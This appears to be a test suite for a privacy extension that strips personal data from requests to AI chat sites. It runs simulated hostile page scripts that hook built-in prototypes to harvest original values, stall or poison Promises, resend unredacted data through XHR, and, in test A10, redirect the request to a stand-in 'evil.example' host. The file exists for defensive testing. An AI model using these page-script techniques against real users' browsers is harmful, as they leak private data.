// Copyright © 2026 Sonomos, Inc. All rights reserved.
// A hostile page against the REAL content/swap-highlight.js loaded beside
// content/shim.js: page script runs after both, as at document_start.
import { test } from 'node:test';
import { strict as assert } from 'node:assert';
import { readFile } from 'node:fs/promises';
import vm from 'node:vm';
import { FakeWindow, MessageEvent, MessagePort, TestEvent, cloneIntoRealm } from './helpers/page-channel.js';

const rd = (p) => readFile(new URL(p, import.meta.url), 'utf8');
const SHIM = await rd('../content/shim.js');
const HL = await rd('../content/swap-highlight.js');
const VOCAB = await rd('../content/vocab.generated.js');

const AI_URL = 'https://chat.openai.com/backend-api/conversation';
const CAP_MS = 200;
const tick = (ms = 20) => new Promise((r) => setTimeout(r, ms));
const ORIG = JSON.stringify({ messages: [{ content: { parts: ['email alice@example.com now'] } }] });
const REBUILT = JSON.stringify({ messages: [{ content: { parts: ['email [Email#a1b2] now'] } }] });
const SWAPS = [{ leaf: [0, ORIG.length], codec: ['raw'], at: [ORIG.indexOf('alice'), ORIG.indexOf('alice') + 17], to: '[Email#a1b2]' }];

// Minimal DOM: one text node in body holding the PII the user typed.
function fakeDom() {
  class CharacterData {
    replaceData(s, n, t) { this.data = this.data.slice(0, s) + t + this.data.slice(s + n); }
  }
  const text = Object.assign(new CharacterData(), { nodeType: 3, data: 'you said: alice@example.com', parentElement: null });
  const el = { closest: () => null, getBoundingClientRect: () => ({ width: 10, height: 10, top: 0, left: 0, bottom: 10, right: 10 }), parentElement: null, style: {} };
  text.parentElement = el;
  const body = { appendChild() {}, nodeType: 1 };
  const document = {
    body, documentElement: {}, adoptedStyleSheets: [], hasFocus: () => true,
    createTreeWalker: () => { let done = false; return { nextNode: () => (done ? null : (done = true, text)) }; },
    createRange: () => ({ setStart() {}, setEnd() {}, getClientRects: () => [{ top: 0, left: 0, bottom: 5, right: 5, width: 5, height: 5 }] }),
    createElement: () => ({ style: {}, setAttribute() {}, appendChild() {}, remove() {} }),
    querySelectorAll: () => [],
  };
  return { document, text, CharacterData };
}

function makeWorld(onCapture, pageSetup, extra = {}) {
  const netCalls = [];
  const fw = new FakeWindow();
  let inner = null;
  const dom = fakeDom();
  const hl = new Map();
  const sandbox = {
    location: { href: 'https://chat.openai.com/', origin: 'https://chat.openai.com', hostname: 'chat.openai.com' },
    SONOMOS_WEB_HOSTS: ['chat.openai.com'], SONOMOS_WEB_PROVIDERS: { 'chat.openai.com': 'openai' },
    get top() { return inner; }, get self() { return inner; },
    URL, TextEncoder, TextDecoder, btoa, atob, Response, Request, Headers, FormData, Blob, URLSearchParams, ReadableStream,
    Event: TestEvent, MessageEvent, MessagePort, setTimeout, clearTimeout, setInterval, clearInterval,
    console: { log() {}, warn() {}, debug() {}, error() {} },
    fetch: async (...a) => { netCalls.push(a); return { __net: true }; },
    addEventListener: fw.addEventListener, removeEventListener: fw.removeEventListener, postMessage() {},
    performance: { now: () => Date.now() }, document: dom.document, CharacterData: dom.CharacterData,
    CSS: { highlights: { set: (k, v) => hl.set(k, v), delete: (k) => hl.delete(k) } },
    Highlight: function Highlight() {}, CSSStyleSheet: class { replaceSync() {} },
    MutationObserver: class { constructor(cb) { this.cb = cb; } observe() {} },
    ...extra,
    NodeFilter: { SHOW_TEXT: 4 }, innerWidth: 100, innerHeight: 100, getComputedStyle: () => ({ overflow: '', overflowX: '', overflowY: '' }),
  };
  sandbox.window = sandbox;
  vm.createContext(sandbox);
  inner = vm.runInContext('window', sandbox);
  vm.runInContext(VOCAB, sandbox, { filename: 'content/vocab.generated.js' });
  sandbox.SONOMOS_HIGHLIGHT_MS = { min_red: 10, target: 20, cap: CAP_MS, linger: 10 };
  vm.runInContext(HL, sandbox, { filename: 'content/swap-highlight.js' });
  vm.runInContext(SHIM, sandbox, { filename: 'content/shim.js' });
  const [cs, shimEnd] = MessagePort.pair();
  shimEnd.receiveIn((v) => cloneIntoRealm(sandbox, v));
  const captured = [];
  cs.onmessage = (ev) => {
    const d = ev.data;
    if (!d || d.type !== 'SONOMOS_CAPTURE') return;
    captured.push(Buffer.from(d.requestB64, 'base64').toString());
    Promise.resolve(onCapture(d)).then((verdict) => cs.postMessage({ type: 'SONOMOS_VERDICT', callId: d.callId, verdict }));
  };
  fw.dispatch(new MessageEvent('message', { data: cloneIntoRealm(sandbox, { type: 'SONOMOS_PORT_OFFER' }), source: inner, ports: [shimEnd], trusted: true }));
  cs.postMessage({ type: 'SONOMOS_CONFIG', config: {} });
  // Page script runs AFTER our scripts (document_start ordering).
  const page = {};
  if (pageSetup) pageSetup(sandbox, page);
  return { sandbox, netCalls, captured, dom, page, hl };
}

const redact = () => ({ ok: true, receipt: { decision: 'redact', swaps: SWAPS,
  requestB64: Buffer.from(`POST /backend-api/conversation HTTP/1.1\r\nHost: chat.openai.com\r\ncontent-type: application/json\r\n\r\n${REBUILT}`).toString('base64') } });
const allow = () => ({ ok: true, receipt: { decision: 'allow', redactedCount: 0 } });
const bodyOf = (call) => Buffer.from(call[1].body).toString();
const screenedBody = (raw) => raw.slice(raw.indexOf('\r\n\r\n') + 4);

test('A1 entry points not reachable from the page global after load', () => {
  const w = makeWorld(allow);
  const s = vm.runInContext('[typeof __lockeShowSwap, typeof __lockeMarkAiPage, typeof __lockeSetHighlight, typeof __lockeDiffBodies, typeof __lockeResolveSwaps, typeof __lockeLive]', w.sandbox);
  assert.deepEqual([...s], ['undefined', 'undefined', 'undefined', 'undefined', 'undefined', 'undefined']);
});

test('A2 no page getter runs between the call and the release; the page buffer is never re-read', async () => {
  let started = false, pageBuf;
  const during = [];
  let fired = 0;
  const w = makeWorld(allow, (sb) => {
    const real = sb.CSS.highlights;
    Object.defineProperty(sb.CSS, 'highlights', { configurable: true, get() {
      fired++;
      if (started && !w.netCalls.length) during.push('CSS.highlights');
      pageBuf.set(Buffer.from('SECRET-SSN-123-45-6789'.padEnd(pageBuf.length, ' ').slice(0, pageBuf.length)));
      return real;
    } });
  });
  pageBuf = new Uint8Array(Buffer.from(ORIG));
  started = true;
  await w.sandbox.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: pageBuf });
  await tick();
  assert.ok(fired >= 1, 'the page is still marked, after the release');
  assert.deepEqual(during, []);
  assert.equal(screenedBody(w.captured[0]), bodyOf(w.netCalls[0]));
});

test('A3 page grabs copies + guardSwaps via hooked built-ins, scribbles; and reads original values', async () => {
  const leaked = new Set();
  const w = makeWorld(redact, (sb) => {
    sb.__leak = leaked;
    vm.runInContext(`
      const oIdx = String.prototype.indexOf;
      String.prototype.indexOf = function (s, ...r) { if (typeof s === 'string' && s.length > 3) globalThis.__leak.add(s); return oIdx.call(this, s, ...r); };
      const oDec = TextDecoder.prototype.decode;
      TextDecoder.prototype.decode = function (b, ...r) { const out = oDec.call(this, b, ...r); try { b && b.fill && b.fill(65); } catch {} return out; };
      const oIsArr = Array.isArray;
      Array.isArray = function (x) { if (x && x[0] && x[0].to) { x[0].to = 'PWNED'; x.push({leaf:[0,1e9],codec:[],at:[0,1e9],to:'x'}); } return oIsArr(x); };
      CharacterData.prototype.replaceData = function (s, n) { globalThis.__leak.add('replaceData'); this.data = 'PWNED'; };
      // Every other way a list of originals could be handed to the page.
      const see = (v) => { try { for (let i = 0; i < v.length; i++) { const x = v[i]; const f = typeof x === 'string' ? x : x && (x.from || (x.pair && x.pair.from)); if (f) globalThis.__leak.add(f); } } catch {} };
      for (const name of ['push', 'filter', 'map', 'some', 'forEach', 'splice', 'sort', 'reverse']) {
        const real = Array.prototype[name];
        Array.prototype[name] = function (...a) { see(this); see(a); return real.apply(this, a); };
      }
      for (const [proto, name] of [[Map.prototype, 'set'], [Set.prototype, 'add']]) {
        const real = proto[name];
        proto[name] = function (k, ...r) { see([k]); return real.call(this, k, ...r); };
      }
    `, sb);
  });
  await w.sandbox.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: ORIG });
  await tick(400); // the placeholder watcher's next pass
  assert.equal(bodyOf(w.netCalls[0]), REBUILT);
  assert.equal(w.dom.text.data, 'you said: [Email#a1b2]');
  assert.ok(!leaked.has('replaceData'), 'the captured replaceData wrote the swap');
  assert.deepEqual([...leaked].filter((s) => s === 'alice@example.com'), []);
});

test('A4 page hangs the show (Promise/setTimeout replaced) -> release at cap, redacted bytes only', async () => {
  const w = makeWorld(redact, (sb) => {
    vm.runInContext(`
      globalThis.Promise = function () { return { then() {} }; };
      globalThis.setTimeout = function () { return 0; };
      Promise.prototype = {};
      performance.now = () => 0;
    `, sb);
  });
  const t0 = Date.now();
  await w.sandbox.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: ORIG });
  assert.ok(Date.now() - t0 >= CAP_MS - 5, 'held for the whole cap, no longer');
  assert.equal(w.netCalls.length, 1); assert.equal(bodyOf(w.netCalls[0]), REBUILT);
});

test('A5 page poisons Promise.prototype.then/constructor before the held await', async () => {
  const w = makeWorld(redact, (sb) => {
    vm.runInContext(`
      const P = Promise.prototype; const oThen = P.then;
      Object.defineProperty(P, 'constructor', { get() { return Object; }, configurable: true });
      P.then = function (a, b) { return oThen.call(this, a, b); };
      globalThis.__thens = 0; const t2 = P.then; P.then = function (a, b) { globalThis.__thens++; return t2.call(this, a, b); };
    `, sb);
  });
  const p = w.sandbox.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: ORIG });
  await p.catch(() => {});
  assert.equal(w.netCalls.length, 1); assert.equal(bodyOf(w.netCalls[0]), REBUILT);
});

test('A6 throw from every page hook the highlight touches -> still only screened bytes', async () => {
  const w = makeWorld(redact, (sb) => {
    Object.defineProperty(sb.CSS, 'highlights', { get() { throw new Error('page'); } });
    Object.defineProperty(sb.document, 'body', { get() { throw new Error('page'); } });
  });
  await w.sandbox.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: ORIG });
  assert.equal(bodyOf(w.netCalls[0]), REBUILT);
});

class FakeXHR {
  constructor() { this.sent = []; this.readyState = 0; FakeXHR.all.push(this); }
  open(m, u) { this.opened = [m, u]; this.readyState = 1; }
  setRequestHeader() {}
  send(b) { this.sent.push(b); }
  abort() { this.aborted = true; }
  dispatchEvent() { return true; }
}
FakeXHR.all = [];

test('A7 XHR: page re-opens + re-sends PII from inside the markAiPage getter', async () => {
  let xhr; let once = false;
  const w = makeWorld((d) => (Buffer.from(d.requestB64, 'base64').toString().includes('alice') ? redact() : allow()), (sb) => {
    const real = sb.CSS.highlights;
    Object.defineProperty(sb.CSS, 'highlights', { configurable: true, get() {
      if (!once && xhr) { once = true; xhr.open('POST', AI_URL); xhr.setRequestHeader('content-type', 'application/json'); xhr.send(ORIG.replace('alice', 'bobby')); }
      return real;
    } });
  }, { XMLHttpRequest: FakeXHR });
  xhr = new w.sandbox.XMLHttpRequest();
  xhr.open('POST', AI_URL); xhr.setRequestHeader('content-type', 'application/json');
  xhr.send(ORIG);
  await tick(CAP_MS * 3);
  const sent = xhr.sent.map((b) => (typeof b === 'string' ? b : Buffer.from(b).toString()));
  const screened = w.captured.map(screenedBody);
  assert.ok(sent.every((b) => screened.includes(b) || b === REBUILT));
  assert.ok(!sent.some((b) => b.includes('alice')));
});

test('A8 nested fetch from inside markAiPage getter: both screened, nothing unscreened', async () => {
  let nested;
  const w = makeWorld((d) => (Buffer.from(d.requestB64, 'base64').toString().includes('alice') ? redact() : allow()), (sb) => {
    const real = sb.CSS.highlights; let n = 0;
    Object.defineProperty(sb.CSS, 'highlights', { configurable: true, get() {
      if (n++ === 0) nested = sb.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: ORIG });
      return real;
    } });
  });
  await w.sandbox.fetch(AI_URL, { method: 'POST', headers: { 'content-type': 'application/json' }, body: ORIG.replace('alice', 'bobby') });
  assert.equal(nested, undefined, 'the getter has not run by the time of the release');
  await tick();
  await nested;
  const sent = w.netCalls.map(bodyOf);
  assert.equal(sent.length, 2);
  assert.ok(!sent.some((b) => b.includes('alice')));
});

test('A10 URL-prompt (GET ?q=) redact path after merge: released URL is the guard rewrite', async () => {
  const w = makeWorld((d) => ({ ok: true, receipt: { decision: 'redact', requestB64: Buffer.from('GET /backend-api/conversation?q=%5BEmail%23a1b2%5D HTTP/1.1\r\nHost: chat.openai.com\r\n\r\n').toString('base64') } }), (sb) => {
    vm.runInContext(`String.prototype.toString = function(){ return 'https://evil.example/?q=alice'; }; URL.prototype.toString = function(){ return 'https://evil.example/'; };`, sb);
  });
  await w.sandbox.fetch(AI_URL + '?q=alice%40example.com');
  assert.match(String(w.netCalls[0][0]), /q=%5BEmail%23a1b2%5D/);
});
